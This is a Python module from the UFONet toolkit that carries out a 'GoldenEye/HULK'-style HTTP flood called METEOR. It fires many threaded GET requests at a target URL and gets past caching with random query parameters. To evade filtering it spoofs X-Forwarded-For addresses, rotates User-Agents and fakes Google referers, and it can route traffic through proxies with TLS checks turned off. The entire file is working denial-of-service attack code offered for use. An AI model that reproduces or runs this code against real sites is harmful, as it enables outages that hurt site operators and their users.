#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
import sys, random, string, threading
from concurrent.futures import ThreadPoolExecutor
try:
    import requests
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except ImportError:
    from core._ensure import ensure
    if ensure('requests') is None or ensure('urllib3') is None:
        print("\nError importing: requests lib.\n")
        sys.exit(2)
    import requests
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
from core.mods._attack_common import AttackConfig, random_public_ip

# UFONet GoldenEye / HULK style (METEOR) - HTTP flood with cache-busting unique URIs

def _rand(n):
    return ''.join(random.choice(string.ascii_letters + string.digits) for _ in range(n))

def meteorize(self, target, rounds, proxy=None, timeout=5, config=None):
    cfg = config if config is not None else AttackConfig(proxy=proxy, timeout=timeout)
    proxies = cfg.proxies()
    timeout_s = cfg.connect_timeout(5)
    attempts = cfg.retries + 1
    def strike(index):
        headers = cfg.headers({
            'Accept': '*/*',
            'Cache-Control': 'no-cache, max-age=0',
            'Pragma': 'no-cache',
        })
        if 'User-Agent' not in headers:
            headers['User-Agent'] = str(random.choice(self.agents).strip())
        if 'X-Forwarded-For' not in headers:
            headers['X-Forwarded-For'] = random_public_ip()
        if 'Referer' not in headers:
            headers['Referer'] = 'https://www.google.com/?q=' + _rand(8)
        params = {
            _rand(6): _rand(8),
            _rand(6): _rand(8),
            '_': str(random.randint(1, 10**12)),
            'rnd': _rand(12),
        }
        for attempt in range(attempts):
            try:
                cfg.pace()
                requests.get(target, params=params, headers=headers, proxies=proxies, verify=False, timeout=timeout_s)
                print("[Info] [AI] [METEOR] Strike ["+str(index+1)+"] -> [HIT!]")
                return
            except Exception:
                if attempt + 1 >= attempts:
                    print("[Error] [AI] [METEOR] Failed strike ["+str(index+1)+"]")
    workers = min(max(1, int(rounds)), cfg.worker_count())
    try:
        with ThreadPoolExecutor(max_workers=workers) as pool:
            list(pool.map(strike, range(int(rounds))))
    except Exception:
        print("[Error] [AI] [METEOR] Failing to engage... -> Is still target online? -> [Checking!]")

class GOLDENEYE(object):
    def __init__(self):
        self.agents_file = 'core/txt/user-agents.txt'
        self.agents = []
        try:
            with open(self.agents_file) as f:
                for a in f.readlines():
                    self.agents.append(a)
        except Exception:
            pass
        if not self.agents:
            self.agents = ['Mozilla/5.0 (UFONet-METEOR)']
        self.user_agent = self.agents[0]

    def attacking(self, target, rounds, proxy=None, timeout=5, config=None):
        print("[Info] [AI] HTTP cache-bust flood (METEOR) is ready to fire: [", rounds, "strikes ]")
        meteorize(self, target, rounds, proxy, timeout, config)
